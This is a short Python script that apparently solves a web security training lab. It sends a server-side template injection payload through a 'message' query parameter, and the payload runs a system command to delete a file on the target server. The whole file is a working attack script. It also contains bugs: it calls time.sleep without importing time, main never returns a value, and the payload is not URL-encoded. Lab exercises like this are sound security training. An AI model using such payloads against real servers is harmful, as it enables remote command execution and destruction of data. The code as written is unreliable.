import requests
import sys
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
proxies = {'http': 'http://127.0.0.1:8080', 'https': 'http://127.0.0.1:8080'}

def ssti(s, url):
    payload = "<%= system('rm /home/carlos/morale.txt') %>"
    r = s.get(url + f"/?message={payload}", verify=False, proxies=proxies, timeout=10)
    print("[*] Performing SSTI to delete /home/carlos/morale.txt")
    return True

def check_solved(s, url, retries=5, delay=1.5):
    for attempt in range(retries):
        r = s.get(url + "/", verify=False, proxies=proxies, timeout=10)
        if "Congratulations" in r.text:
            print("[+] Lab solved!")
            return True
        if attempt < retries - 1:
            time.sleep(delay)
    print("[-] Lab not solved yet")
    return False    

def main():
    if len(sys.argv) != 2:
        print(f"[+] Usage: {sys.argv[0]} <URL>")
        sys.exit(0)

    url = sys.argv[1].strip().rstrip("/")
    s = requests.Session()

    ssti(s, url)
    check_solved(s, url)

if __name__ == "__main__":
    sys.exit(0 if main() else 1)